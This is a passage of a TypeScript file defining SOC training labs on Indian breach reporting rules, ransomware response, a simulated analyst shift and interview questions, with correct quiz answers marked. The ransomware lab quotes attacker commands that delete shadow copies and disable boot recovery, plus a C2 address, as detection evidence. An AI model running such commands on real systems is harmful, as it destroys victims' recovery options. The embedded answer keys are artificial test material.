          '[LAB] SOAR PLAYBOOKS — COMPLETE',
          '[LAB] ═══════════════════════════════════════',
          '[LAB] Time saved: ~42 minutes vs manual',
          '[LAB] Achievement: Automation Expert ⚙️'
        ]
      }
    ]
  }
];

// ═══════════════════════════════════════════════════════════════
// MODULE 16: GRC, Compliance & Regulatory Reporting
// ═══════════════════════════════════════════════════════════════
export const module16ExpandedLabs: LabDefinition[] = [
  {
    id: 'lab-m16-compliance-reporting-deep',
    title: 'CERT-In & DPDP Compliance — Incident Reporting Under Pressure',
    description: 'Handle a real data breach scenario requiring both CERT-In 6-hour incident reporting AND DPDP Act breach notification. Navigate regulatory timelines, prepare reports with correct content, and coordinate with legal — all while the IR team works containment.',
    moduleId: 16,
    difficulty: 'intermediate',
    duration: 40,
    objectives: [
      'Execute CERT-In 6-hour incident reporting procedure',
      'Identify DPDP Act breach notification requirements',
      'Prepare compliance reports with correct mandatory content',
      'Coordinate SOC-Legal workflow during active incidents',
      'Manage multiple regulatory deadlines simultaneously'
    ],
    prerequisites: ['Module 14: Incident Response'],
    passingScore: 80,
    tags: ['grc', 'certin', 'dpdp', 'compliance', 'reporting'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'India\'s Cyber Regulatory Landscape',
        instruction: 'Two key regulations every Indian SOC analyst must know:\n\n1. CERT-In Direction 70B/2022:\n• Mandatory reporting of 20+ cyber incident types\n• Deadline: 6 HOURS from detection\n• Covers: Ransomware, data breach, defacement, phishing campaigns, unauthorized access\n• Non-compliance: Legal penalties\n\n2. Digital Personal Data Protection (DPDP) Act 2023:\n• Notification to Data Protection Board for personal data breaches\n• Notification to affected individuals (data principals)\n• Timeline: "Without unreasonable delay"\n• Covers: Any unauthorized processing of personal data\n\nThe SOC detects, Legal/DPO reports — but the SOC must know WHAT to escalate and WHEN.',
        learningOutcome: 'Understand CERT-In and DPDP reporting obligations',
        terminalOutput: [
          '[LEGAL] CERT-In Direction 70B/2022 — Active',
          '[LEGAL] DPDP Act 2023 — Active',
          '[LEGAL] AGH DPO: Anjali Desai',
          '[LEGAL] CERT-In Portal: incident.cert-in.org.in'
        ]
      },
      {
        id: 1,
        phase: 'demo',
        title: 'The Breach Scenario',
        instruction: 'INCIDENT TIMELINE:\n\n16:45 — EDR alert: Data exfiltration from SRV-CRM-01\n16:50 — Investigation confirms: Attacker accessed customer database\n17:00 — Scope identified:\n  • 15,000 customer records accessed\n  • Data includes: names, emails, phone numbers, purchase history\n  • 2,500 records include payment card partial data (last 4 digits)\n  • Data exfiltrated to external IP via encrypted channel\n\n17:05 — L2 confirms: TRUE POSITIVE data breach\n\nCERT-In 6-hour clock starts: 16:45\nCERT-In reporting deadline: 22:45\n\nCurrent time: 17:10\nTime remaining: 5 hours 35 minutes',
        learningOutcome: 'Understand how regulatory timelines begin and track',
        terminalOutput: [
          '[INCIDENT] Data breach confirmed: SRV-CRM-01',
          '[SCOPE] 15,000 customer records exfiltrated',
          '[CERT-IN] Clock started: 16:45 | Deadline: 22:45',
          '[DPDP] Personal data breach — notification required'
        ]
      },
      {
        id: 2,
        phase: 'guided',
        title: 'Is This CERT-In Reportable?',
        instruction: 'CERT-In reportable incidents include:\n• Targeted scanning/probing\n• Compromise of critical systems\n• Unauthorized access\n• Data breach\n• Ransomware\n• Website defacement\n• Phishing campaigns\n\nThis incident involves unauthorized access AND data exfiltration from a CRM system.\n\nIs it reportable?',
        validation: {
          type: 'select',
          options: [
            { id: 'yes_mandatory', label: 'YES — Mandatory. Data breach + unauthorized access are explicitly listed. Report within 6 hours.', isCorrect: true },
            { id: 'yes_optional', label: 'Only if CERT-In specifically asks', isCorrect: false },
            { id: 'no', label: 'No — CRM data isn\'t critical infrastructure', isCorrect: false },
            { id: 'depends', label: 'Depends on the amount of data', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Data breach and unauthorized access are both explicitly listed in CERT-In Direction 70B. Reporting is mandatory within 6 hours regardless of data volume.',
            incorrect: 'Any data breach or unauthorized access is mandatory to report under CERT-In Direction 70B, regardless of the system\'s criticality or data volume.'
          }
        },
        learningOutcome: 'Classify incidents against CERT-In reporting criteria'
      },
      {
        id: 3,
        phase: 'hands_on',
        title: 'Prepare CERT-In Report Content',
        instruction: 'CERT-In mandatory report fields:\n\n1. Date & time of incident detection\n2. Type of cyber incident\n3. Systems affected (count and type)\n4. Brief description of the incident\n5. Initial response actions taken\n6. Impact assessment (current understanding)\n7. Point of contact for follow-up\n\nWhich of these must you provide to Legal/DPO to prepare the CERT-In report?',
        validation: {
          type: 'multi_select',
          options: [
            { id: 'time', label: 'Detection time: 16:45, Confirmed: 17:05', isCorrect: true },
            { id: 'type', label: 'Type: Data breach — unauthorized access and exfiltration', isCorrect: true },
            { id: 'systems', label: 'Systems: SRV-CRM-01 (CRM database), 15,000 records', isCorrect: true },
            { id: 'response', label: 'Response: Server isolated, investigation ongoing, L2 engaged', isCorrect: true },
            { id: 'ransom', label: 'Ransom demand amount (not applicable — this isn\'t ransomware)', isCorrect: false }
          ],
          feedback: {
            correct: 'Excellent! You provided all mandatory fields: time, type, systems, and response actions. Legal/DPO can now prepare the CERT-In submission.',
            incorrect: 'CERT-In needs: when (detection time), what (incident type), where (affected systems), and how (response actions). Provide facts, not assumptions.'
          }
        },
        learningOutcome: 'Prepare accurate information for CERT-In incident reports'
      },
      {
        id: 4,
        phase: 'hands_on',
        title: 'DPDP Act Breach Assessment',
        instruction: 'The exfiltrated data includes:\n• Names ✓ (personal data)\n• Emails ✓ (personal data)\n• Phone numbers ✓ (personal data)\n• Purchase history ✓ (personal data)\n• Partial card data (last 4 digits)\n\nUnder DPDP Act 2023, is this a reportable personal data breach?',
        validation: {
          type: 'select',
          options: [
            { id: 'yes', label: 'YES — Personal data (names, contacts) was accessed and exfiltrated without authorization. Must notify Board AND affected individuals.', isCorrect: true },
            { id: 'no_partial', label: 'NO — Only last 4 digits of cards, no full card data', isCorrect: false },
            { id: 'maybe', label: 'Only if individuals complain', isCorrect: false },
            { id: 'cert_only', label: 'CERT-In report covers DPDP too', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Names + emails + phones = personal data under DPDP. Unauthorized access and exfiltration = breach. Must notify Data Protection Board AND 15,000 affected individuals. CERT-In and DPDP are SEPARATE obligations.',
            incorrect: 'Any personal data (name, email, phone) that is accessed without authorization triggers DPDP notification obligations. CERT-In and DPDP are separate regulatory requirements.'
          }
        },
        learningOutcome: 'Assess incidents against DPDP Act personal data breach criteria',
        consequence: {
          correct: { message: 'DPDP obligations identified', terminalOutput: ['[DPDP] Personal data breach confirmed', '[DPDP] Board notification required', '[DPDP] 15,000 individuals to be notified'] },
          incorrect: { message: 'DPDP notification missed — regulatory penalty risk', riskScoreChange: 20 }
        }
      },
      {
        id: 5,
        phase: 'interpret',
        title: 'Regulatory Timeline Management',
        instruction: 'You now have TWO regulatory obligations running in parallel:\n\n1. CERT-In: Report by 22:45 (5h 35m from now)\n2. DPDP: Notify Board "without unreasonable delay"\n\nYour role as L1 SOC analyst in this process?',
        validation: {
          type: 'select',
          options: [
            { id: 'soc_role', label: 'Provide accurate incident data to Legal/DPO who handle regulatory submissions — SOC provides facts, Legal handles filings', isCorrect: true },
            { id: 'file_yourself', label: 'File the CERT-In report yourself', isCorrect: false },
            { id: 'wait', label: 'Wait until investigation is complete before involving Legal', isCorrect: false },
            { id: 'ignore', label: 'Compliance is Legal\'s problem, not SOC', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! L1 SOC provides: detection time, incident type, affected systems, scope, and response actions. Legal/DPO uses this to file CERT-In and DPDP notifications. SOC and Legal work IN PARALLEL with containment.',
            incorrect: 'SOC doesn\'t file regulatory reports, but SOC MUST provide timely, accurate incident data so Legal can meet deadlines. If SOC delays information, Legal can\'t meet the 6-hour CERT-In deadline.'
          }
        },
        learningOutcome: 'Understand the SOC-Legal coordination workflow for regulatory compliance'
      },
      {
        id: 6,
        phase: 'takeaway',
        title: 'Regulatory Compliance Mastery',
        instruction: 'You navigated dual regulatory obligations during an active breach.\n\nKey lessons:\n✓ CERT-In 6-hour clock starts at DETECTION, not confirmation\n✓ DPDP applies to ANY personal data breach\n✓ CERT-In and DPDP are SEPARATE obligations\n✓ SOC provides facts → Legal handles filings\n✓ Never delay reporting waiting for "complete" information\n✓ Compliance runs IN PARALLEL with containment, not after',
        learningOutcome: 'Navigate regulatory compliance during active security incidents',
        terminalOutput: [
          '[LAB] ═══════════════════════════════════════',
          '[LAB] COMPLIANCE REPORTING — COMPLETE',
          '[LAB] ═══════════════════════════════════════',
          '[LAB] Achievement: Compliance Champion 📋'
        ]
      }
    ]
  }
];

// ═══════════════════════════════════════════════════════════════
// MODULE 17: Real-World SOC Scenarios
// ═══════════════════════════════════════════════════════════════
export const module17ExpandedLabs: LabDefinition[] = [
  {
    id: 'lab-m17-ransomware-full',
    title: 'Ransomware Incident — Detection to Recovery (Full Lifecycle)',
    description: 'Handle a complete ransomware incident from the first EDR alert through containment, evidence preservation, stakeholder communication, CERT-In reporting, and recovery planning. This lab synthesizes skills from all previous modules.',
    moduleId: 17,
    difficulty: 'advanced',
    duration: 50,
    objectives: [
      'Detect ransomware from EDR behavioral indicators',
      'Execute rapid containment preventing lateral spread',
      'Preserve evidence for forensics and legal proceedings',
      'Coordinate multi-team incident response',
      'Navigate recovery decisions (backup vs ransom)',
      'Handle CERT-In and DPDP obligations'
    ],
    prerequisites: ['Module 14: IR', 'Module 12: EDR', 'Module 16: GRC'],
    passingScore: 80,
    tags: ['ransomware', 'incident-response', 'capstone', 'real-world'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'Ransomware — The Most Feared SOC Alert',
        instruction: 'Ransomware combines EVERY skill you\'ve learned:\n\n• DETECTION — Recognize encryption behavior, shadow copy deletion, ransom notes\n• TRIAGE — Confirm TP, assess scope, identify variant\n• CONTAINMENT — Network isolation before lateral spread\n• IR — NIST lifecycle execution under extreme pressure\n• COMPLIANCE — CERT-In 6-hour, DPDP if personal data involved\n• RECOVERY — Backup restoration vs ransom payment analysis\n\nAt AGH, ransomware is a Severity 1 / Priority 1 incident triggering the full IR plan.\n\nThis lab tests EVERYTHING.',
        learningOutcome: 'Understand why ransomware requires integrated multi-skill response',
        terminalOutput: [
          '[THREAT] Ransomware: #1 financially motivated cyber threat',
          '[AGH] Severity 1 IR Plan: Auto-activates for ransomware',
          '[AGH] Backup status: Daily snapshots, 30-day retention',
          '[ALERT] ⚠️ INCOMING CRITICAL ALERT...'
        ]
      },
      {
        id: 1,
        phase: 'tool_intro',
        title: 'EDR Alert — Ransomware Behavior Detected',
        instruction: 'EDR CRITICAL ALERT:\n\n═══ ALERT: RANSOMWARE-BEHAVIOR ═══\nHost: SRV-FIN-02 (Finance file server)\nProcess: explorer.exe → cmd.exe → legit_update.exe\nBehavior Indicators:\n• 847 files modified in 90 seconds\n• File extensions changed: .xlsx → .ALPHV\n• vssadmin.exe executed: "delete shadows /all /quiet"\n• bcdedit.exe executed: "/set {default} recoveryenabled No"\n• Ransom note created: "RECOVER-FILES.txt" in 12 directories\n\nNetwork Activity:\n• Outbound HTTPS to 45.77.134.92:443 (C2 beacon, every 30 seconds)\n• SMB connections attempted to SRV-FIN-03, SRV-HR-01\n\nTimestamp: 14:32:15 IST',
        learningOutcome: 'Read EDR ransomware behavioral alerts with embedded evidence',
        terminalOutput: [
          '[EDR] ═══════════════════════════════════════',
          '[EDR] CRITICAL: RANSOMWARE-BEHAVIOR',
          '[EDR] Host: SRV-FIN-02 | PID: 4521',
          '[EDR] Files encrypted: 847 in 90 seconds',
          '[EDR] Shadow copies: DELETED',
          '[EDR] Recovery mode: DISABLED',
          '[EDR] C2: 45.77.134.92:443 (active beacon)',
          '[EDR] LATERAL: SMB attempts to SRV-FIN-03, SRV-HR-01',
          '[EDR] ═══════════════════════════════════════'
        ]
      },
      {
        id: 2,
        phase: 'guided',
        title: 'Confirm and Classify',
        instruction: 'Review the EDR evidence:\n\n• Mass file modification (847 files in 90 seconds)\n• Extension change to ".ALPHV" (known ALPHV/BlackCat variant)\n• Shadow copy deletion (prevents local recovery)\n• Recovery mode disabled (prevents safe mode recovery)\n• Ransom note created\n• Active C2 beacon\n• Lateral movement attempts\n\nClassification?',
        validation: {
          type: 'select',
          options: [
            { id: 'confirmed', label: 'CONFIRMED RANSOMWARE — ALPHV/BlackCat variant. Severity 1. Immediate containment required.', isCorrect: true },
            { id: 'maybe', label: 'Possibly ransomware — need more investigation', isCorrect: false },
            { id: 'fp', label: 'False positive — legitimate file migration', isCorrect: false },
            { id: 'malware', label: 'Malware but not ransomware', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Mass encryption + known variant extension + shadow copy deletion + ransom note = unambiguous ransomware. No further investigation needed before containment. Every second counts.',
            incorrect: 'This is unambiguous: mass file encryption + .ALPHV extension + shadow copy deletion + ransom note. There is ZERO ambiguity. Contain NOW.'
          }
        },
        learningOutcome: 'Confirm ransomware classification from EDR behavioral evidence'
      },
      {
        id: 3,
        phase: 'hands_on',
        title: 'Rapid Containment Sequence',
        instruction: 'You have confirmed active ransomware with lateral movement attempts.\n\nThe ransomware is trying to reach SRV-FIN-03 and SRV-HR-01 via SMB.\n\nWhat is the correct containment sequence?',
        validation: {
          type: 'select',
          options: [
            { id: 'isolate_all', label: '1) Isolate SRV-FIN-02 (active encryption) → 2) Isolate SRV-FIN-03 and SRV-HR-01 (targeted) → 3) Block C2 IP at firewall → 4) Notify L2/IR', isCorrect: true },
            { id: 'c2_first', label: 'Block C2 first, then isolate', isCorrect: false },
            { id: 'notify_first', label: 'Notify L2 first, then contain', isCorrect: false },
            { id: 'infected_only', label: 'Only isolate SRV-FIN-02', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct sequence! Isolate the actively encrypting host FIRST (stop damage), then isolate targeted hosts (prevent spread), then block C2 (cut attacker communication), then notify (in parallel if possible). Speed > perfection.',
            incorrect: 'The infected host is actively encrypting — isolate it FIRST. Then protect targets. Then cut C2. Notification happens in parallel, never before containment.'
          }
        },
        learningOutcome: 'Execute the correct containment sequence for multi-host ransomware',
        consequence: {
          correct: { message: 'Containment successful!', terminalOutput: ['[CONTAINMENT] SRV-FIN-02: ISOLATED (encryption stopped)', '[CONTAINMENT] SRV-FIN-03: ISOLATED (preventive)', '[CONTAINMENT] SRV-HR-01: ISOLATED (preventive)', '[FIREWALL] 45.77.134.92: BLOCKED', '[IR] L2 Ravi Kumar: NOTIFIED'] },
          incorrect: { message: 'Ransomware spread during delay', alertsChange: 5, riskScoreChange: 30 }
        }
      },
      {
        id: 4,
        phase: 'hands_on',
        title: 'Scope Assessment & Evidence',
        instruction: 'Post-containment assessment:\n\n• SRV-FIN-02: ~12,000 files encrypted (.ALPHV)\n• SRV-FIN-03: NOT encrypted (isolation in time)\n• SRV-HR-01: NOT encrypted (isolation in time)\n• Ransom demand: 50 BTC (~₹17.5 Crore)\n• Last clean backup: 6 hours ago\n• Memory dump: Collected from SRV-FIN-02\n\nDoes this incident require CERT-In reporting?',
        validation: {
          type: 'select',
          options: [
            { id: 'yes_6h', label: 'YES — Ransomware is explicitly listed. 6-hour deadline started at 14:32 (deadline: 20:32)', isCorrect: true },
            { id: 'yes_24h', label: 'YES — But we have 24 hours to report', isCorrect: false },
            { id: 'no', label: 'NO — Files encrypted but not stolen', isCorrect: false },
            { id: 'later', label: 'Wait until recovery is complete', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Ransomware is a mandatory CERT-In reportable incident. 6-hour clock started at detection (14:32). Legal must be notified NOW so they can prepare the submission.',
            incorrect: 'Ransomware is explicitly listed in CERT-In Direction 70B. Deadline is 6 hours from detection, not confirmation. Report with available information — you don\'t need complete forensics.'
          }
        },
        learningOutcome: 'Trigger regulatory reporting obligations during ransomware incidents'
      },
      {
        id: 5,
        phase: 'interpret',
        title: 'Recovery Decision',
        instruction: 'Recovery options:\n\nOption A: Restore from 6-hour-old backup\n• Data loss: 6 hours of Finance work\n• Recovery time: ~4 hours\n• Cost: Internal staff time\n• Risk: Known good state\n\nOption B: Pay 50 BTC ransom\n• No guarantee of decryption\n• Funds criminal organization\n• May violate sanctions\n• Could be targeted again\n\nOption C: Wait for law enforcement/decryptor\n• ALPHV decryptor: None publicly available\n• Recovery time: Indefinite\n• Business impact: Finance operations halted\n\nRecommendation?',
        validation: {
          type: 'select',
          options: [
            { id: 'backup', label: 'Option A — Restore from backup. 6 hours of data loss is acceptable vs. paying criminals with no guarantee.', isCorrect: true },
            { id: 'pay', label: 'Option B — Pay ransom for fastest recovery', isCorrect: false },
            { id: 'wait', label: 'Option C — Wait for decryptor', isCorrect: false },
            { id: 'negotiate', label: 'Negotiate the ransom amount down', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Backup restoration is always preferred: known good state, no funding criminals, no sanctions risk. 6-hour data loss is manageable. Eradicate malware FIRST, then restore.',
            incorrect: 'Never pay ransom: no guarantee of decryption, funds criminals, potential sanctions violations, and makes you a repeat target. Backup restoration is the standard recovery path.'
          }
        },
        learningOutcome: 'Make evidence-based recovery decisions for ransomware incidents'
      },
      {
        id: 6,
        phase: 'takeaway',
        title: 'Ransomware Response — Complete',
        instruction: 'You executed a complete ransomware incident response.\n\nSkills synthesized:\n✓ Module 12: EDR analysis (process tree, behavioral indicators)\n✓ Module 11: Alert classification (confirmed TP instantly)\n✓ Module 14: IR lifecycle (containment sequence, evidence)\n✓ Module 16: CERT-In 6-hour reporting\n✓ Module 10: Stakeholder communication\n✓ Module 15: Recovery planning\n\nThis is what a SOC L1 analyst does when it matters most.',
        learningOutcome: 'Execute end-to-end ransomware incident response',
        terminalOutput: [
          '[LAB] ═══════════════════════════════════════',
          '[LAB] RANSOMWARE RESPONSE — COMPLETE',
          '[LAB] ═══════════════════════════════════════',
          '[LAB] Containment: 3 minutes (EXCELLENT)',
          '[LAB] Lateral spread: PREVENTED',
          '[LAB] Achievement: Ransomware Responder 🛡️'
        ]
      }
    ]
  }
];

// ═══════════════════════════════════════════════════════════════
// MODULE 18: Full SOC Shift Simulation
// ═══════════════════════════════════════════════════════════════
export const module18ExpandedLabs: LabDefinition[] = [
  {
    id: 'lab-m18-soc-shift-deep',
    title: 'Full SOC Shift — 8-Hour Operational Simulation',
    description: 'Experience a compressed SOC shift with multiple simultaneous alerts, competing SLA deadlines, management pressure, user interruptions, and a critical escalation. Manage your queue, triage under pressure, and complete shift handover.',
    moduleId: 18,
    difficulty: 'advanced',
    duration: 60,
    objectives: [
      'Manage a multi-alert queue under SLA pressure',
      'Make rapid triage decisions with incomplete information',
      'Handle management interruptions while investigating',
      'Prioritize dynamically as new alerts arrive',
      'Complete professional shift handover documentation'
    ],
    prerequisites: ['All previous modules'],
    passingScore: 80,
    tags: ['capstone', 'soc-shift', 'simulation', 'pressure', 'queue-management'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'Your Shift Begins',
        instruction: 'Welcome to your SOC L1 shift.\n\nShift: Morning (06:00 – 14:00 IST)\nYou\'re the only L1 analyst on duty.\nL2 backup: Ravi Kumar (on-call, 15-min response)\n\nYour incoming handover from night shift:\n• "Quiet night. 2 medium alerts closed as FP. No open investigations."\n• SLA compliance: 99.1%\n• Known issue: Zscaler proxy had intermittent delays 03:00-05:00 (resolved)\n\nCurrent queue: Empty\nStability Score: 95/100\n\nLet\'s see how long that lasts.',
        learningOutcome: 'Start a shift with proper situational awareness from handover',
        terminalOutput: [
          '[SOC] ═══════════════════════════════════════',
          '[SOC] SHIFT START: 06:00 IST',
          '[SOC] Analyst: YOU (L1)',
          '[SOC] Queue: 0 pending',
          '[SOC] SLA: 99.1% compliant',
          '[SOC] ═══════════════════════════════════════'
        ]
      },
      {
        id: 1,
        phase: 'hands_on',
        title: '07:15 — First Alerts of the Day',
        instruction: 'Three alerts arrive within 5 minutes:\n\nALERT A: LOW — Port scan from 185.220.101.45 → 10.0.1.0/24\n  SLA: 8 hours | Auto-enrichment: Known scanner IP\n\nALERT B: HIGH — Multiple failed logins (23) for "admin" on DC-01\n  SLA: 30 minutes | Source: 10.0.3.15 (internal IP)\n\nALERT C: MEDIUM — Unusual DNS query to newly registered domain\n  SLA: 4 hours | Host: WKS-MKT-008\n\nPriority order?',
        validation: {
          type: 'select',
          options: [
            { id: 'b_c_a', label: 'B (HIGH, 30min SLA) → C (MEDIUM, 4hr SLA) → A (LOW, 8hr SLA)', isCorrect: true },
            { id: 'a_b_c', label: 'A → B → C (chronological order)', isCorrect: false },
            { id: 'c_b_a', label: 'C → B → A (newest first)', isCorrect: false },
            { id: 'a_c_b', label: 'A (quick to close) → C → B', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Always Severity × SLA urgency. HIGH with 30-minute SLA first. Then MEDIUM. LOW port scans can wait — they\'re automated and common.',
            incorrect: 'Priority = Severity × SLA deadline. The HIGH alert with 30-minute SLA is most urgent.'
          }
        },
        learningOutcome: 'Prioritize alert queue by severity and SLA',
        timeLimit: 60
      },
      {
        id: 2,
        phase: 'hands_on',
        title: '07:20 — Investigate Alert B (Failed Logins)',
        instruction: 'Investigating Alert B: 23 failed logins for "admin" on DC-01\n\nSIEM Details:\n• Source: 10.0.3.15 (WKS-IT-003 — IT department workstation)\n• Account: "admin" (local admin, not domain admin)\n• Time: 07:10-07:15 (business hours starting)\n• Logon Type: 2 (Interactive/Console)\n• Sub Status: 0xC000006A (wrong password)\n\nYou check CMDB: WKS-IT-003 belongs to Suresh Patel (IT Support).\nYou check Change Management: CM-9920 — "Suresh testing new admin password policy enforcement"\n\nClassification?',
        validation: {
          type: 'select',
          options: [
            { id: 'btp', label: 'Benign TP — IT admin testing password policy as per change management ticket. Close with documentation.', isCorrect: true },
            { id: 'tp', label: 'True Positive — Brute force attack from inside', isCorrect: false },
            { id: 'fp', label: 'False Positive — Rule shouldn\'t have fired', isCorrect: false },
            { id: 'escalate', label: 'Escalate to L2 immediately', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Internal IT workstation + IT user + change management ticket + business hours + local admin (not domain admin) = authorized testing. Close as Benign TP, document the CM ticket reference.',
            incorrect: 'Check the full context: internal IP, IT department user, active change management ticket for password policy testing. This is authorized activity.'
          }
        },
        learningOutcome: 'Use change management context to classify alerts'
      },
      {
        id: 3,
        phase: 'hands_on',
        title: '09:30 — CRITICAL Alert During Routine Work',
        instruction: 'You\'re writing up Alert C when a CRITICAL alert fires:\n\nALERT D: CRITICAL — PowerShell C2 beacon detected\n• Host: WKS-FIN-042\n• Process: outlook.exe → powershell.exe → rundll32.exe\n• C2: hxxps://cdn-update[.]xyz every 60 seconds\n• SLA: 15 minutes (deadline: 09:45)\n\nYou still have Alert C (MEDIUM, DNS query) open.\n\nAction?',
        validation: {
          type: 'select',
          options: [
            { id: 'switch', label: 'IMMEDIATELY switch to Alert D — CRITICAL C2 beacon with 15-min SLA supersedes everything. Note Alert C progress, return after D is handled.', isCorrect: true },
            { id: 'finish_c', label: 'Finish Alert C first, then handle D', isCorrect: false },
            { id: 'both', label: 'Work both simultaneously', isCorrect: false },
            { id: 'delegate', label: 'Ask someone else to handle D', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! CRITICAL with active C2 beacon = drop everything. Save your progress on Alert C (you\'ll return), and switch to D immediately. C2 beaconing means an attacker may have active access.',
            incorrect: 'A CRITICAL alert with active C2 always preempts MEDIUM work. Active C2 = attacker has real-time access to the network. Every minute matters.'
          }
        },
        learningOutcome: 'Dynamically reprioritize when critical alerts arrive during routine work',
        consequence: {
          correct: { message: 'Fast switch to critical alert!', terminalOutput: ['[QUEUE] Alert C: PAUSED (progress saved)', '[QUEUE] Alert D: ACTIVE — CRITICAL C2 beacon', '[SLA] 14 minutes remaining'] },
          incorrect: { message: 'C2 beacon active — attacker maintaining access', riskScoreChange: 20 }
        }
      },
      {
        id: 4,
        phase: 'hands_on',
        title: '09:35 — Manager Pressure During Critical Investigation',
        instruction: 'While investigating the C2 beacon, you receive:\n\n📧 SOC Manager (09:35): "Monthly SLA report due to CISO by 10:00. Can you pull the numbers?"\n📧 User (09:36): "My VPN isn\'t working, can you help?"\n📧 L2 Ravi (09:37): "Saw the C2 alert — what\'s the status?"\n\nYou\'re 5 minutes into the C2 investigation with 10 minutes of SLA remaining.\n\nResponse priority?',
        validation: {
          type: 'select',
          options: [
            { id: 'ravi_first', label: 'Reply to Ravi (2 seconds: "Investigating, will update in 5 min"), continue C2 investigation, defer manager report and VPN help until after critical alert resolved', isCorrect: true },
            { id: 'manager_first', label: 'Manager\'s report — deadline is 10:00', isCorrect: false },
            { id: 'user_first', label: 'Help the VPN user — customer service', isCorrect: false },
            { id: 'ignore_all', label: 'Ignore everything — focus on investigation', isCorrect: false }
          ],
          feedback: {
            correct: 'Perfect prioritization! Quick acknowledgment to L2 (they\'re your backup), continue critical investigation, defer non-urgent tasks. CRITICAL security alerts ALWAYS take precedence over administrative tasks.',
            incorrect: 'Active C2 investigation with SLA ticking = highest priority. Quick ack to L2 (2 seconds). Manager report and VPN support are important but not urgent — handle after the critical alert.'
          }
        },
        learningOutcome: 'Manage competing demands during critical security investigations'
      },
      {
        id: 5,
        phase: 'interpret',
        title: '13:30 — Shift Summary & Handover Prep',
        instruction: 'Your shift summary:\n\n• Alerts processed: 11\n• Closed as FP/BTP: 7\n• Escalated to L2: 1 (Alert D — C2 beacon, contained and under IR investigation)\n• Closed as TP: 1 (Alert D — network isolation performed)\n• Still open: 2 (Alert A: port scan, Alert C: DNS query — low/medium)\n• SLA breaches: 0\n• Critical incident: 1 (handled within SLA)\n\nWhat goes into your handover for the afternoon analyst?',
        validation: {
          type: 'multi_select',
          options: [
            { id: 'critical_status', label: 'Alert D status: C2 beacon contained, IR investigation ongoing with Ravi (L2)', isCorrect: true },
            { id: 'open_alerts', label: 'Alert A and C remain open — current status and SLA deadlines', isCorrect: true },
            { id: 'env_note', label: 'Zscaler proxy issue from last night is resolved (from night shift handover)', isCorrect: true },
            { id: 'manager_report', label: 'SOC Manager\'s SLA report was sent late — FYI', isCorrect: true },
            { id: 'personal', label: 'Vent about the stressful shift', isCorrect: false }
          ],
          feedback: {
            correct: 'Complete handover! Critical incident status, open alerts with SLA, environment context, and administrative notes. Professional and actionable.',
            incorrect: 'Include: active investigation status, open alerts, environment notes, and any outstanding admin tasks. Keep it professional and actionable.'
          }
        },
        learningOutcome: 'Compile comprehensive shift handover documentation'
      },
      {
        id: 6,
        phase: 'takeaway',
        title: 'SOC Shift — Complete',
        instruction: 'You survived a full SOC shift.\n\nOperational skills demonstrated:\n✓ Queue prioritization (Severity × SLA)\n✓ Dynamic reprioritization when critical alerts arrive\n✓ Alert classification using multiple evidence sources\n✓ Management pressure handling during investigations\n✓ SLA compliance under multi-alert load\n✓ Professional shift handover\n\nThis is what SOC L1 looks like every day. You are ready.',
        learningOutcome: 'Complete a full SOC shift with multi-alert management',
        terminalOutput: [
          '[SOC] ═══════════════════════════════════════',
          '[SOC] SHIFT COMPLETE — 14:00 IST',
          '[SOC] ═══════════════════════════════════════',
          '[SOC] Alerts: 11 processed | SLA: 100%',
          '[SOC] Critical incidents: 1 (contained)',
          '[SOC] Performance: EXCELLENT',
          '[SOC] Achievement: SOC Warrior 🏆'
        ]
      }
    ]
  }
];

// ═══════════════════════════════════════════════════════════════
// MODULE 19: Assessment & Interview Preparation
// ═══════════════════════════════════════════════════════════════
export const module19ExpandedLabs: LabDefinition[] = [
  {
    id: 'lab-m19-interview-assessment-deep',
    title: 'SOC L1 Interview Simulation — Technical & Scenario Assessment',
    description: 'Face a realistic SOC L1 interview with technical questions, scenario-based problem solving, and behavioral questions. Get scored on accuracy, reasoning quality, and communication clarity.',
    moduleId: 19,
    difficulty: 'advanced',
    duration: 45,
    objectives: [
      'Answer SOC L1 technical interview questions accurately',
      'Solve scenario-based problems demonstrating SOC judgment',
      'Articulate investigation methodology clearly',
      'Demonstrate MITRE ATT&CK knowledge in context',
      'Show readiness for real SOC operations'
    ],
    prerequisites: ['All previous modules'],
    passingScore: 80,
    tags: ['interview', 'assessment', 'career', 'certification'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'Interview Preparation — What Interviewers Look For',
        instruction: 'SOC L1 interviews assess:\n\n1. TECHNICAL KNOWLEDGE — Event IDs, log types, protocols, tools\n2. METHODOLOGY — How you investigate, not just what you know\n3. JUDGMENT — When to escalate, when to close, when to ask for help\n4. COMMUNICATION — Can you explain findings to technical and non-technical audiences?\n5. PRESSURE HANDLING — How do you perform under time constraints?\n\nInterviewers care MORE about your reasoning process than the final answer. Always explain WHY you chose your answer.',
        learningOutcome: 'Understand what SOC hiring managers evaluate',
        terminalOutput: [
          '[INTERVIEW] Mock interview starting...',
          '[INTERVIEW] Format: Technical → Scenarios → Behavioral',
          '[INTERVIEW] Tip: Explain your reasoning, not just the answer',
          '[INTERVIEW] Ready? Let\'s begin.'
        ]
      },
      {
        id: 1,
        phase: 'hands_on',
        title: 'Technical Question 1 — Windows Event IDs',
        instruction: 'Interviewer: "You\'re reviewing Windows Security logs. You see Event ID 4625 followed by Event ID 4624 from the same source IP. What does this sequence tell you?"',
        validation: {
          type: 'select',
          options: [
            { id: 'correct', label: 'Failed login attempt (4625) followed by successful login (4624) — possible credential compromise. Check if the source IP is internal or external, how many failures preceded success, and whether this is normal for the user.', isCorrect: true },
            { id: 'partial', label: '4625 is a failed login and 4624 is a successful login', isCorrect: false },
            { id: 'wrong', label: 'Two different users logged in', isCorrect: false },
            { id: 'unsure', label: 'I would need to look up the Event IDs', isCorrect: false }
          ],
          feedback: {
            correct: 'Excellent answer! You identified the events, explained the security implication (credential compromise), AND outlined next investigation steps. This is what interviewers want to hear.',
